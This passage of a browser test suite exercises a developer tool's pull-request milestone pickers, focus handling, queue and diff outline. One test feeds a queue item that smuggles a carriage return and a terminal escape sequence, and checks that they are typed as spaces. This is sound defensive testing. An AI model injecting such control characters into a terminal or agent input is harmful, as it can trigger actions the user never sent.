  assert.deepEqual(asked, [false], 'read just now: nothing to ask again');
  assert.equal(await fresh.locator('#queue-body .pull-note').textContent(), 'Read just now');
  await fresh.locator('#queue-body .tab[data-tab="local"]').click();
  await fresh.locator('#queue-body .tab[data-tab="pulls"]').click();
  await fresh.waitForSelector('#queue-body .pull-note');
  assert.deepEqual(asked, [false], 'and not on a second visit either');
  const again = fresh.waitForResponse('**/api/pulls');
  await fresh.locator('#queue-body .pull-reload').click();
  await again;
  assert.deepEqual(asked, [false, true]);
  await fresh.close();
});

// The pie opens a breakdown of the milestone: every count the line draws a
// part of, as a table, without folding or unfolding the group under it.
test('a milestone\'s pie opens a breakdown of its counts, which Escape and a second press close', { skip }, async () => {
  const { fresh } = await pullsPage();
  const fold = fresh.locator('[data-group="p:1"]');
  const pie = fold.locator('summary .breakdown');
  const pop = fresh.locator('.milestone-pop');
  const isOpen = () => fold.evaluate((d) => d.open);
  const before = await isOpen();
  assert.equal(await pie.getAttribute('aria-label'), '4 of 15 done: 1 pull request merged, 3 issues closed; show the breakdown');
  await pie.click();
  await pop.waitFor();
  assert.equal(await isOpen(), before, 'the press is the pie\'s, not the fold\'s');
  assert.equal(await pop.locator('.head').textContent(), 'v1.0 · due Wednesday, October 14, 2026');
  assert.deepEqual(await pop.locator('tr').evaluateAll((rs) => rs.map((r) => [...r.children].map((c) => c.textContent))), [
    ['', 'open', 'merged', 'closed'], ['pull requests', '2', '1', '1'], ['issues', '9', '–', '3']]);
  assert.equal(await pop.locator('p').last().textContent(), '4 of 15 done, leaving out the 1 pull request closed without merging');
  assert.equal(await pop.getAttribute('aria-label'), 'v1.0: what it holds');
  // At the pie, by its anchor: under it, or over it where the foot would cut it off.
  const [p, b] = await Promise.all([pop.boundingBox(), pie.boundingBox()]);
  const gap = Math.min(Math.abs(p.y - (b.y + b.height)), Math.abs(b.y - (p.y + p.height)));
  assert.ok(gap < 8 && Math.abs(p.x - b.x) < 2, JSON.stringify({ p, b }));
  // Escape closes it, and so does a second press of the same pie.
  await fresh.keyboard.press('Escape');
  await pop.waitFor({ state: 'hidden' });
  await pie.click();
  await pop.waitFor();
  await pie.click();
  await pop.waitFor({ state: 'hidden' });
  // From the keyboard, Enter on the pie opens it and does not fold the group either.
  await pie.focus();
  await fresh.keyboard.press('Enter');
  await pop.waitFor();
  assert.equal(await isOpen(), before);
  await fresh.keyboard.press('Enter');
  await pop.waitFor({ state: 'hidden' });
  // A repaint takes the pie away, and the breakdown with it, rather than
  // leaving it anchored to nothing.
  await pie.click();
  await pop.waitFor();
  // Searched from the page, not typed: a click in the box would be the
  // popover's light dismiss, and close it whatever the repaint did.
  await fresh.locator('#queue-pull-search').evaluate((el) => {
    el.value = 'fix';
    el.dispatchEvent(new Event('input', { bubbles: true }));
  });
  await pop.waitFor({ state: 'hidden' });
  await fresh.close();
});

test('searching the pull requests narrows the rows and counts them, and a row\'s chip lists the milestones it can go to', { skip }, async () => {
  const { fresh, typed } = await pullsPage();
  const search = fresh.locator('#queue-pull-search');
  await search.fill('copilot');
  // Only the groups with a match, as the issue search draws them.
  assert.deepEqual(await pullGroupsOf(fresh), ['p:1|v1.0 (1) 9 issues 1 merged due 5 days ago|open|20']);
  await search.fill('nothing is called this');
  assert.equal(await fresh.locator('#queue-body .pull-groups').textContent(), 'No matching pull requests.' + await fresh.locator('#queue-body .pull-note').textContent());
  await search.fill('copilot');
  assert.equal(await fresh.locator('#queue-body .tab[data-tab="pulls"]').textContent(), 'PRs (1)');
  assert.equal(await fresh.evaluate(() => document.activeElement.id), 'queue-pull-search', 'the box keeps its focus');
  await search.fill('');
  assert.equal(await fresh.locator('#queue-body .tab[data-tab="pulls"]').textContent(), 'PRs (3)');
  // The chip opens none and every open milestone in rank, each with when it
  // is due, the row's own marked; and the list is one picker, which goes to
  // whichever row's chip was pressed last.
  const twelve = fresh.locator('.item[data-pull="12"]');
  await fresh.locator('[data-group="p:1"] summary .count').click();
  await openChip(fresh, 12);
  assert.deepEqual(await chipRows(fresh), ['No milestone', 'v1.0 [on]', 'Needed soon', 'Not urgent']);
  assert.equal(await fresh.locator(`${PULL_POP} [data-key="1"] .picker-detail`).textContent(), 'due 5 days ago');
  await fresh.keyboard.press('Escape');
  assert.equal(await fresh.evaluate(() => document.activeElement.closest('.item')?.dataset.pull), '12', 'Escape hands the focus back to the chip');
  // A pull request usually belongs where the issue it closes is: that
  // milestone is the top row, under which issue is there.
  await openChip(fresh, 30);
  assert.deepEqual(await chipRows(fresh), ['(where #5 is)', 'Not urgent', 'No milestone [on]', 'v1.0', 'Needed soon']);
  await fresh.locator(`${PULL_POP} .picker-search`).fill('#5');
  assert.deepEqual(await chipRows(fresh), ['Not urgent'], 'found by the issue too');
  await fresh.keyboard.press('Escape');
  assert.equal(await fresh.locator('button[data-picker="pull-milestone"]').count(), 1, 'one picker, on one row');
  assert.equal(await fresh.locator(`${chipOf(30)}[data-picker]`).count(), 1);
  // ▶ types the title with its link, unsent; ↓ copies it into Local as a pull request.
  await twelve.locator('button[title^="type into the coding agent"]').click();
  assert.deepEqual(typed, [`${pr.title} (${pr.url})`]);
  await twelve.locator('button[title="copy into your queue"]').click();
  await fresh.waitForFunction(() => document.querySelector('#queue-body .tab[data-tab="local"]')?.textContent === 'Local (1)');
  await fresh.locator('#queue-body .tab[data-tab="local"]').click();
  assert.equal(await fresh.locator('#queue-body .item .tag.pull').textContent(), 'PR #12');
  await fresh.close();
});

test('a milestone picked in a pull request row\'s chip is written at once and only from the open list, and a refusal reads the listing again; Switch is the PR pane\'s', { skip }, async () => {
  const { fresh, asked } = await pullsPage();
  const moves = [];
  let release;
  const written = new Promise((r) => { release = r; });
  await fresh.route('**/api/pull/milestone', async (r) => { moves.push(r.request().postDataJSON()); await written; return r.fulfill({ json: { ok: true } }); });
  const chip = fresh.locator(chipOf(30));
  const before = asked.length;
  // The closed chip only opens: a letter on its way to the terminal does
  // nothing, and an arrow opens the list and moves through it. Nothing is
  // written until Enter or a click on a row.
  await chip.focus();
  await fresh.keyboard.press('n');
  assert.equal(await fresh.locator(`${PULL_POP}:popover-open`).count(), 0);
  await fresh.keyboard.press('ArrowDown');
  await fresh.waitForSelector(`${PULL_POP}:popover-open`);
  await fresh.keyboard.press('ArrowDown');
  await fresh.keyboard.press('ArrowDown');
  await fresh.waitForTimeout(100);
  assert.deepEqual(moves, []);
  await fresh.locator(`${PULL_POP} .picker-search`).fill('needed');
  await fresh.keyboard.press('Enter');
  // The row stays where it is until GitHub's listing has it, and says so.
  await fresh.waitForFunction((sel) => document.querySelector(sel)?.textContent.startsWith('moving to Needed soon…'), chipOf(30));
  assert.equal(await chip.isDisabled(), true);
  assert.deepEqual(moves, [{ number: 30, milestone: 'Needed soon' }]);
  // Then it goes to its new group, which stays folded, and the keyboard is on
  // the line of the one it left, which held nothing else.
  await fresh.route('**/api/pulls', (r) => { asked.push(r.request().postDataJSON().fresh); return r.fulfill({ json: { ...PULLS, age: 0, pulls: PULLS.pulls.map((p) => (p.number === 30 ? { ...p, milestone: 4 } : p)) } }); });
  release();
  await fresh.waitForSelector('[data-group="p:4"]:not([open]) .item[data-pull="30"]', { state: 'attached' });
  await fresh.waitForFunction(() => document.activeElement?.matches?.('[data-group="p:none"] > summary'));
  await until('the listing to be asked for', () => asked.length > before);
  await fresh.locator('[data-group="p:4"] summary .count').click();
  assert.equal(await chip.locator('.picker-value').textContent(), 'Needed soon', 'an undated milestone\'s chip is its title');
  assert.equal(await chip.isDisabled(), false);
  assert.deepEqual(asked.slice(before), [true], 'read fresh once GitHub has it');
  // A refusal is a notice, the chip goes back to where the row still is, and the
  // listing is read again, in case that is what the server and page differ on.
  await fresh.route('**/api/pull/milestone', (r) => r.fulfill({ status: 500, json: { error: '"x" is not an open milestone the PRs tab listed' } }));
  const again = fresh.waitForResponse('**/api/pulls');
  await pickChip(fresh, 30, '3');
  await fresh.waitForFunction(() => document.querySelector('#notices > li.bad .text')?.textContent.startsWith('PR #30 not moved: "x" is not an open milestone'));
  await again;
  await fresh.waitForFunction((sel) => document.querySelector(sel)?.disabled === false, chipOf(30));
  assert.equal(await chip.locator('.picker-value').textContent(), 'Needed soon');
  assert.equal(asked.length, before + 2);
  // A closed milestone is listed only on the row that is on it, and cannot be picked.
  await fresh.route('**/api/pulls', (r) => r.fulfill({ json: { ...PULLS, age: 0,
    milestones: [...PULLS.milestones, { number: 9, title: 'v0.9', dueOn: null, description: '', closed: true }],
    pulls: PULLS.pulls.map((p) => (p.number === 20 ? { ...p, milestone: 9 } : p)) } }));
  await fresh.locator('#queue-body .pull-reload').click();
  await fresh.waitForSelector('[data-group="p:9"]');
  await fresh.locator('[data-group="p:9"] summary .count').click();
  await openChip(fresh, 20);
  assert.deepEqual(await chipRows(fresh), ['No milestone', 'v1.0', 'v0.9 (closed) [off] [on]', 'Needed soon', 'Not urgent']);
  // Shut first: in Firefox's layout the open list lies over the next row's chip.
  await fresh.keyboard.press('Escape');
  await openChip(fresh, 30);
  assert.deepEqual(await chipRows(fresh), ['(where #5 is)', 'Not urgent', 'No milestone [on]', 'v1.0', 'Needed soon']);
  await fresh.keyboard.press('Escape');
  await fresh.route('**/api/pulls', (r) => { asked.push(r.request().postDataJSON().fresh); return r.fulfill({ json: { ...PULLS, age: 0 } }); });
  await fresh.locator('#queue-body .pull-reload').click();
  await fresh.waitForFunction(() => !document.querySelector('[data-group="p:9"]'));
  // Dropped onto a group's line, the row moves there; an issue's row is not
  // taken (until 2026-10-21 the drop never reached movePull at all), and a row
  // dropped on the group it is already in sends nothing.
  await fresh.route('**/api/pull/milestone', (r) => { moves.push(r.request().postDataJSON()); return r.fulfill({ json: { ok: true } }); });
  assert.equal(await dropRow(fresh, '[data-group="p:none"] summary', PULL_DRAG, 12), true);
  assert.equal(await dropRow(fresh, '[data-group="p:none"] summary', ISSUE_DRAG, 58), false, 'an issue is not dropped here');
  assert.equal(await dropRow(fresh, '[data-group="p:none"] summary', PULL_DRAG, 30), true);
  await fresh.waitForTimeout(200);
  assert.deepEqual(moves.slice(1), [{ number: 12, milestone: null }]);
  await fresh.waitForFunction((sel) => !document.querySelector(sel).disabled, chipOf(12));
  // Switch goes through the PR pane's own route, and is disabled on a dirty tree.
  const switched = [];
  await fresh.route('**/api/pr/switch', (r) => { switched.push(r.request().postDataJSON()); return r.fulfill({ json: { ...status, nameWithOwner: 'gaurav/prcoder', queue: [] } }); });
  await fresh.locator('.item[data-pull="30"] .pr-go').click();
  await fresh.waitForFunction(() => document.querySelector('#notices > li[data-kind="switched"]')?.textContent.includes('Switched to'));
  assert.deepEqual(switched, [{ url: `${REPO}/pull/30` }]);
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, nameWithOwner: 'gaurav/prcoder', queue: [], dirtyFiles: ['a.js'] } }));
  const polled = fresh.waitForResponse('**/api/status');
  await fresh.evaluate(() => document.getElementById('pr-refresh').click());
  await polled;
  // From the poll alone, with no tab change to redraw the rows.
  await fresh.waitForFunction(() => document.querySelector('.item[data-pull="30"] .pr-go')?.disabled, null, { timeout: 5000 });
  assert.equal(await fresh.locator('.item[data-pull="30"] .pr-go').getAttribute('title'), 'Commit or stash your changes first');
  await fresh.close();
});

const pullsWith = (moved) => ({ ...PULLS, age: 0, pulls: PULLS.pulls.map((p) => (p.number in moved ? { ...p, milestone: moved[p.number] } : p)) });

// As on the Issues tab: the listing is seconds long, and the row does not wait for it.
test('a pull request moves group once GitHub has the move, without waiting for the listing to be read again', { skip }, async () => {
  const { fresh } = await pullsPage();
  await noToast(fresh);
  const writes = await holdRoute(fresh, '**/api/pull/milestone');
  const reads = await holdRoute(fresh, '**/api/pulls');
  await pickChip(fresh, 30, '4');
  await until('the write', () => writes.length === 1);
  assert.equal(await fresh.locator('[data-group="p:none"] .item[data-pull="30"] .pull-ms .picker-value').textContent(), 'moving to Needed soon…');
  await writes[0]({ ok: true });
  await fresh.waitForSelector('[data-group="p:4"] .item[data-pull="30"]', { state: 'attached', timeout: 5000 });
  assert.equal(await toastText(fresh), 'PR #30 moved to Needed soon');
  assert.equal(await fresh.locator(chipOf(30)).isDisabled(), false);
  await until('the listing to be asked for', () => reads.length === 1);
  // Off a milestone is said as that.
  assert.equal(await dropRow(fresh, '[data-group="p:none"] summary', PULL_DRAG, 12), true);
  await until('the second write', () => writes.length === 2);
  await writes[1]({ ok: true });
  await until('the toast', async () => await toastText(fresh) === 'PR #12 taken off its milestone');
  await fresh.close();
});

// #30 on no milestone, with enough others beside it that the list scrolls.
const untriaged = (n) => pullOf({ number: n, title: `Untriaged ${n}`, url: `${REPO}/pull/${n}`, headRefName: `u${n}`, createdAt: '2026-10-01T00:00:00Z', updatedAt: '2026-10-02T00:00:00Z',
  additions: n, deletions: 0, changedFiles: 1, lines: n, merge: 'ready', milestone: null });
const PULL_TRIAGE = { ...PULLS, pulls: [...PULLS.pulls, ...[41, 42, 43, 44, 45, 46].map(untriaged)] };

test('moving pull request after pull request stays in the group they are moved from, with the focus on the next', { skip }, async () => {
  const { fresh } = await pullsPage(PULL_TRIAGE);
  const writes = await holdRoute(fresh, '**/api/pull/milestone');
  const reads = await holdRoute(fresh, '**/api/pulls');
  await noToast(fresh);
  const list = fresh.locator('#queue-list');
  await fresh.locator(chipOf(43)).evaluate((el) => el.scrollIntoView({ block: 'center' }));
  const top = await list.evaluate((el) => el.scrollTop);
  assert.ok(top > 0, 'the list is scrolled');
  const count = (group) => fresh.locator(`[data-group="${group}"] summary .count`).first().textContent();
  assert.deepEqual([await count('p:none'), await count('p:4')], ['7', '0']);
  await pickChip(fresh, 43, '4');
  // Smallest first, so #44 is under #43; at once, with the write still out.
  await focusOn(fresh, chipOf(44));
  await until('the first write', () => writes.length === 1);
  await writes[0]({ ok: true });
  await fresh.waitForSelector('[data-group="p:4"]:not([open]) .item[data-pull="43"]', { state: 'attached' });
  assert.deepEqual([await count('p:none'), await count('p:4')], ['6', '1']);
  await focusOn(fresh, chipOf(44));
  assert.ok(Math.abs(await list.evaluate((el) => el.scrollTop) - top) < 1, 'the list has not moved');
  // From the keyboard alone, ↓ opens the next one's list.
  await fresh.keyboard.press('ArrowDown');
  await fresh.waitForSelector(`${PULL_POP}:popover-open`);
  await fresh.locator(`${PULL_POP} .picker-search`).fill('not urgent');
  await fresh.keyboard.press('Enter');
  await focusOn(fresh, chipOf(45));
  await until('the second write', () => writes.length === 2);
  await writes[1]({ ok: true });
  await fresh.waitForSelector('[data-group="p:3"]:not([open]) .item[data-pull="44"]', { state: 'attached' });
  // The last row has none below it, so the focus goes to the one above.
  await noToast(fresh);
  await pickChip(fresh, 30, '1');
  await focusOn(fresh, chipOf(46));
  // A refusal leaves the row, and the focus where it has got to.
  await until('the third write', () => writes.length === 3);
  await writes[2]({ error: 'no push access' }, 500);
  await until('the notice', async () => (await fresh.locator('#notices > li.bad .text').allTextContents()).includes('PR #30 not moved: no push access'));
  assert.equal(await fresh.locator(`[data-group="p:none"] ${chipOf(30)}`).isDisabled(), false);
  await focusOn(fresh, chipOf(46));
  // Nor does the listing landing behind them take it.
  await reads[0]({ ...PULL_TRIAGE, age: 0 });
  await until('the read after the last move', () => reads.length === 2);
  await reads[1]({ ...PULL_TRIAGE, age: 0, pulls: PULL_TRIAGE.pulls.map((p) => ({ ...p, title: `${p.title}!`, milestone: { 43: 4, 44: 3 }[p.number] ?? p.milestone })) });
  await fresh.waitForFunction(() => document.querySelector('.item[data-pull="46"] .text').textContent.endsWith('!'));
  await focusOn(fresh, chipOf(46));
  await fresh.close();
});

test('a pull request dropped on a second milestone while its first move is out goes on to the second', { skip }, async () => {
  const { fresh } = await pullsPage(PULL_TRIAGE);
  const writes = await holdRoute(fresh, '**/api/pull/milestone');
  await holdRoute(fresh, '**/api/pulls');
  assert.equal(await dropRow(fresh, '[data-group="p:4"] summary', PULL_DRAG, 42), true);
  await until('the first write', () => writes.length === 1);
  // Dropped where it is already going, it is not sent again.
  await dropRow(fresh, '[data-group="p:4"] summary', PULL_DRAG, 42);
  await dropRow(fresh, '[data-group="p:3"] summary', PULL_DRAG, 42);
  await until('the second write', () => writes.length === 2);
  await writes[0]({ ok: true });
  await fresh.waitForSelector('[data-group="p:4"] .item[data-pull="42"]', { state: 'attached' });
  assert.equal(await fresh.locator(`${chipOf(42)} .picker-value`).textContent(), 'moving to Not urgent…', 'the first landing does not end the second');
  await writes[1]({ ok: true });
  await fresh.waitForSelector('[data-group="p:3"] .item[data-pull="42"]', { state: 'attached' });
  assert.equal(await fresh.locator(chipOf(42)).isDisabled(), false);
  assert.equal(writes.length, 2);
  await fresh.close();
});

test('every control on a pull request\'s row keeps the focus when a listing lands', { skip }, async () => {
  const { fresh } = await pullsPage();
  await noToast(fresh);
  const row = '.item[data-pull="30"]';
  let n = 0;
  await fresh.route('**/api/pulls', (r) => { n += 1; return r.fulfill({ json: { ...PULLS, age: 0, pulls: PULLS.pulls.map((p) => ({ ...p, title: `${p.title} ${n}` })) } }); });
  for (const control of ['.tag.pull', '.pr-go', '.pull-ms', '.actions button:nth-child(1)', '.actions button:nth-child(2)', '.pull-closes a']) {
    const before = n;
    // A press on ⟳ would take the focus, so it is clicked from the page.
    await fresh.evaluate(([s]) => { document.querySelector('#queue-body .pull-reload').click(); document.querySelector(s).focus(); }, [`${row} ${control}`]);
    await fresh.waitForFunction(([s, t]) => document.querySelector(s).textContent.endsWith(` ${t}`), [`${row} .text`, before + 1]);
    assert.equal(await fresh.evaluate((s) => document.activeElement === document.querySelector(s), `${row} ${control}`), true, control);
  }
  await fresh.close();
});

test('a group\'s line keeps the focus when a listing lands after the last row under it has moved', { skip }, async () => {
  const { fresh } = await pullsPage();
  await fresh.route('**/api/pull/milestone', (r) => r.fulfill({ json: { ok: true } }));
  const reads = await holdRoute(fresh, '**/api/pulls');
  await noToast(fresh);
  await pickChip(fresh, 30, '4');
  await focusOn(fresh, '[data-group="p:none"] > summary');
  await until('the listing to be asked for', () => reads.length === 1);
  const landed = pullsWith({ 30: 4 });
  await reads[0]({ ...landed, pulls: landed.pulls.map((p) => ({ ...p, title: `${p.title}!` })) });
  await fresh.waitForFunction(() => document.querySelector('.item[data-pull="30"] .text').textContent.endsWith('!'));
  await focusOn(fresh, '[data-group="p:none"] > summary');
  await fresh.close();
});

test('a pull request moved from one list keeps the focus, since it goes nowhere', { skip }, async () => {
  const { fresh } = await pullsPage(PULL_TRIAGE);
  await fresh.route('**/api/pull/milestone', (r) => r.fulfill({ json: { ok: true } }));
  await holdRoute(fresh, '**/api/pulls');
  await fresh.locator('.pull-controls .pull-group').selectOption('none');
  await noToast(fresh);
  await pickChip(fresh, 42, '4');
  await fresh.waitForFunction((s) => document.querySelector(s)?.textContent.startsWith('Needed soon'), chipOf(42));
  await focusOn(fresh, chipOf(42));
  await fresh.close();
});

test('moving the only pull request a search has left in a group puts the focus on the search', { skip }, async () => {
  const { fresh } = await pullsPage(PULL_TRIAGE);
  await fresh.route('**/api/pull/milestone', (r) => r.fulfill({ json: { ok: true } }));
  await holdRoute(fresh, '**/api/pulls');
  await noToast(fresh);
  await fresh.locator('#queue-pull-search').fill('Untriaged 42');
  await fresh.waitForFunction(() => document.querySelectorAll('#queue-body .item[data-pull]').length === 1);
  await pickChip(fresh, 42, '4');
  await fresh.waitForSelector('[data-group="p:4"] .item[data-pull="42"]');
  assert.equal(await fresh.locator('[data-group="p:none"]').count(), 0);
  await focusOn(fresh, '#queue-pull-search');
  await fresh.close();
});

test('a listing of the pull requests asked for before a move does not put the row back when it lands after', { skip }, async () => {
  const { fresh } = await pullsPage();
  await fresh.route('**/api/pull/milestone', (r) => r.fulfill({ json: { ok: true } }));
  const reads = await holdRoute(fresh, '**/api/pulls');
  await fresh.locator('#queue-body .pull-reload').click();
  await until('the first read', () => reads.length === 1);
  assert.equal(await dropRow(fresh, '[data-group="p:4"] summary', PULL_DRAG, 30), true);
  await fresh.waitForSelector('[data-group="p:4"] .item[data-pull="30"]', { state: 'attached', timeout: 5000 });
  await reads[0]({ ...PULLS, age: 0 });
  await until('the read asked for after the move', () => reads.length === 2);
  assert.equal(await fresh.locator('[data-group="p:4"] .item[data-pull="30"]').count(), 1, 'the older read has it on none');
  await reads[1](pullsWith({ 30: 3 }));
  await fresh.waitForSelector('[data-group="p:3"] .item[data-pull="30"]', { state: 'attached', timeout: 5000 });
  await fresh.close();
});

// An item's text need not have come through the input: a hand-edited queue
// file can hold anything, and a \r in it would submit the turn unclicked.
test('▶ types an item\'s control characters as spaces', { skip }, async () => {
  const { fresh, typed, rows } = await refPage(() => ({ json: { ref: null } }),
    [{ text: 'do this\rand\u001b[2Jthat', done: false, issue: null, deleted: false }]);
  await fresh.waitForSelector('#queue-body .item');
  await rows().locator('button[title^="type into the coding agent"]').click();
  await fresh.waitForFunction(() => document.querySelector('#queue-body .tab.on')?.textContent.startsWith('Local (0)'));
  assert.deepEqual(typed, ['do this and [2Jthat']);
  await fresh.close();
});

// Text with nothing that looks like a reference never asks GitHub at all.
test('text with no reference is added without a lookup', { skip }, async () => {
  let asked = 0;
  const { fresh, add, rows } = await refPage(() => { asked++; return { json: { ref: null } }; });
  await add('just a reminder');
  await fresh.waitForSelector('#queue-body .item');
  assert.deepEqual(await rows().locator('.text').allTextContents(), ['just a reminder']);
  assert.equal(await rows().locator('.tag').count(), 0);
  assert.equal(asked, 0);
  await fresh.close();
});

// With the socket closed nothing is typed, so ▶ must not mark it done: done
// moves it out of Active, and the item would be gone from view unsent.
test('▶ with Claude disconnected types nothing and leaves the item active', { skip }, async () => {
  const fresh = await newPage();
  const queue = [{ text: 'send me', done: false, issue: null, deleted: false }];
  const puts = [];
  await fresh.routeWebSocket(/\/pty(\?|$)/, (ws) => ws.close());
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, queue } }));
  await fresh.route('**/api/queue', (r) => {
    if (r.request().method() === 'PUT') puts.push(r.request().postDataJSON());
    return r.fulfill({ json: queue });
  });
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item');
  await fresh.waitForFunction(() => document.getElementById('term-host').textContent.includes('coding agent exited'));
  await fresh.locator('#queue-body .item button[title^="type into the coding agent"]').click();
  await fresh.waitForFunction(() => document.getElementById('toast').textContent.includes('not connected'));
  assert.deepEqual(puts, []);
  assert.deepEqual(await fresh.locator('#queue-body .item .text').allTextContents(), ['send me']);
  await fresh.close();
});

// A second click while the first issue was still being filed filed a second
// issue for the same item, and only one of them left the queue behind it.
test('◎ files one issue however quickly it is clicked twice', { skip }, async () => {
  const fresh = await newPage();
  const queue = [{ text: 'file me', done: false, issue: null, deleted: false }];
  let filed = 0;
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, queue } }));
  await fresh.route('**/api/queue', (r) => r.fulfill({ json: queue }));
  // A move: the issue is filed and the item comes back off the list.
  await fresh.route('**/api/queue/to-issue', async (r) => {
    filed++;
    await new Promise((res) => setTimeout(res, 300));
    return r.fulfill({ json: [] });
  });
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item');
  const issue = fresh.locator('#queue-body .item button[title="move into a new issue"]');
  await issue.click();
  await issue.click({ force: true, timeout: 1000 }).catch(() => {});
  await fresh.waitForFunction(() => !document.querySelector('#queue-body .item'));
  assert.equal(filed, 1);
  await fresh.close();
});

// A diff opens with its outline closed, so the tests about the outline itself
// start from a browser that has asked for it.
const outlineShown = () => localStorage.setItem('prcoder:outline', 'on');

// The outline takes a third of the pane from the diff, so it waits to be asked
// for: *Outline* in the header is all a file with hunks shows of it. Asked for,
// it stays for the next file and the next load.
test('a diff opens with its outline closed, until Outline is pressed', { skip }, async () => {
  const fresh = await newPage();
  await fresh.route('**/api/diff', (r) => {
    const { path } = r.request().postDataJSON();
    return r.fulfill({ json: { path, patch: '@@ -1,1 +1,1 @@ first\n-a\n+b\n@@ -9,1 +9,1 @@ second\n-c\n+d' } });
  });
  const open = async () => {
    await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
    await fresh.locator('.file[data-path="evil.js"] .path').click();
    await fresh.waitForSelector('#diff-body .dl');
  };
  const shown = () => fresh.evaluate(() => ({
    off: document.getElementById('diff').classList.contains('outline-off'),
    side: getComputedStyle(document.getElementById('diff-side')).display !== 'none',
    button: getComputedStyle(document.getElementById('diff-outline-show')).display !== 'none',
    focus: document.activeElement?.id,
  }));
  await open();
  const closed = await shown();
  assert.deepEqual([closed.off, closed.side, closed.button], [true, false, true], 'closed, with Outline in the header');
  assert.equal(await fresh.textContent('#diff-outline-show'), 'Outline2', 'and the number of hunks beside it');
  assert.match(await fresh.getAttribute('#diff-outline-show', 'title'), /2 hunks/);
  // A button is named by its content, not its title, so without a label of
  // its own a screen reader would say "Outline2".
  assert.equal(await fresh.getByRole('button', { name: 'Outline (2 hunks)', exact: true }).count(), 1);
  await fresh.click('#diff-outline-show');
  assert.deepEqual(await shown(), { off: false, side: true, button: false, focus: 'diff-outline-hide' });
  assert.equal(await fresh.locator('#diff-outline button').count(), 2);
  // Each row: the hunk's name, then the line it starts at and what it changes.
  assert.deepEqual(await fresh.$$eval('#diff-outline button', (bs) => bs.map((b) =>
    [b.querySelector('.name').textContent, ...[...b.querySelectorAll('.nums span')].map((s) => s.textContent)])),
  [['first', '1', '+1', '−1'], ['second', '9', '+1', '−1']]);
  // Named in words, not "first1+1−1" run together.
  for (const name of ['first (line 1, +1, −1)', 'second (line 9, +1, −1)']) {
    assert.equal(await fresh.locator('#diff-outline').getByRole('button', { name, exact: true }).count(), 1, name);
  }

  await fresh.reload();
  await fresh.waitForSelector('#pr-head .pr-title');
  await open();
  assert.equal((await shown()).side, true, 'still shown after a reload');
  await fresh.close();
});

// A screen into a long hunk, its @@ line is still at the top of the pane to
// say which function this is; and an outline row scrolls to the start of its
// hunk, back past headers pinned under the current one too. Where each hunk
// starts is read off the row after its header: the header itself is wherever
// it is pinned.
test('a hunk\'s header stays at the top of its hunk, and an outline row scrolls to its start', { skip }, async () => {
  const fresh = await newPage();
  const filler = Array.from({ length: 80 }, (_, i) => ` line ${i}`).join('\n');
  const patch = ['first', 'second', 'third'].map((name, i) => `@@ -${i * 100 + 1},81 +${i * 100 + 1},81 @@ ${name}\n-a\n+b\n${filler}`).join('\n');
  await fresh.route('**/api/diff', (r) => r.fulfill({ json: { path: r.request().postDataJSON().path, patch } }));
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="evil.js"] .path').click();
  await fresh.waitForSelector('#diff-body .dl.head');
  // Which header is drawn at the top of the body, and how far the body's top
  // is from the start of each hunk (0: exactly at it).
  const at = () => fresh.evaluate(() => {
    const body = document.getElementById('diff-body').getBoundingClientRect();
    const heads = [...document.querySelectorAll('#diff-body .dl.head')];
    const on = document.elementFromPoint(body.left + 40, body.top + 8);
    return {
      // Flush with the top of the body: a gap there shows the lines scrolling by.
      gap: Math.round(on?.closest('.dl')?.getBoundingClientRect().top - body.top),
      pinned: on?.closest('.dl')?.textContent.replace(/^@@.*@@ /, ''),
      starts: heads.map((h) => Math.round(h.nextElementSibling.getBoundingClientRect().top - h.offsetHeight - body.top)),
    };
  });

  // Scrolled a screen into the first hunk, its header is what the top shows.
  await fresh.$eval('#diff-body', (el) => { el.scrollTop = 600; });
  let now = await at();
  assert.deepEqual([now.pinned, now.gap], ['first', 0]);
  assert.ok(now.starts[0] < -500, `the first hunk starts well above: ${now.starts[0]}`);

  const row = async (n) => {
    await fresh.locator('#diff-outline button').nth(n).click();
    return at();
  };
  await fresh.click('#diff-outline-show');
  now = await row(2);
  assert.deepEqual([now.pinned, now.starts[2]], ['third', 0], 'a row forward is its hunk, at the top');
  now = await row(1);
  assert.deepEqual([now.pinned, now.starts[1]], ['second', 0], 'and one back');
  now = await row(0);
  assert.deepEqual([now.pinned, now.starts[0]], ['first', 0]);
  await fresh.close();
});

// Pinned headers hide each other, and the code, only by covering them. So a
// header longer than the pane stays one line under Wrap, or its second line
// shows under the next hunk's; and it stays across the pane when a long line
// is scrolled sideways, or the code shows beside it.
test('a pinned header covers the pane\'s width and the headers before it', { skip }, async () => {
  const fresh = await newPage();
  const long = `function aLongName(${'anArgument, '.repeat(40)})`;
  const wide = 'x'.repeat(600);
  const filler = Array.from({ length: 80 }, (_, i) => ` line ${i} ${wide}`).join('\n');
  const patch = [long, 'second'].map((name, i) => `@@ -${i * 100 + 1},81 +${i * 100 + 1},81 @@ ${name}\n-a${wide}\n+b${wide}\n${filler}`).join('\n');
  await fresh.route('**/api/diff', (r) => r.fulfill({ json: { path: r.request().postDataJSON().path, patch } }));
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="evil.js"] .path').click();
  await fresh.waitForSelector('#diff-body .dl.head');
  // What is drawn at the body's top left and top right, and just under the
  // second header: the index of the header there, or the row's own text.
  const drawn = () => fresh.evaluate(() => {
    const body = document.getElementById('diff-body');
    const heads = [...document.querySelectorAll('#diff-body .dl.head')];
    const { left, top } = body.getBoundingClientRect();
    const at = (x, y) => {
      const row = document.elementFromPoint(left + x, top + y)?.closest('.dl');
      return heads.includes(row) ? heads.indexOf(row) : row?.textContent.slice(0, 2);
    };
    return [at(4, 8), at(body.clientWidth - 4, 8), at(4, heads[1].offsetHeight + 6)];
  });
  const heights = () => fresh.$$eval('#diff-body .dl.head', (els) => els.map((el) => el.offsetHeight));
  // Scroll the second hunk's start to the body's top, as its outline row does,
  // without opening the outline, which would narrow the pane.
  const toSecond = () => fresh.$eval('#diff-body', (body) => {
    const head = body.querySelectorAll('.dl.head')[1];
    body.scrollTop += head.nextElementSibling.getBoundingClientRect().top - head.offsetHeight - body.getBoundingClientRect().top;
  });

  // Unwrapped, at both ends of a sideways scroll longer than the pane.
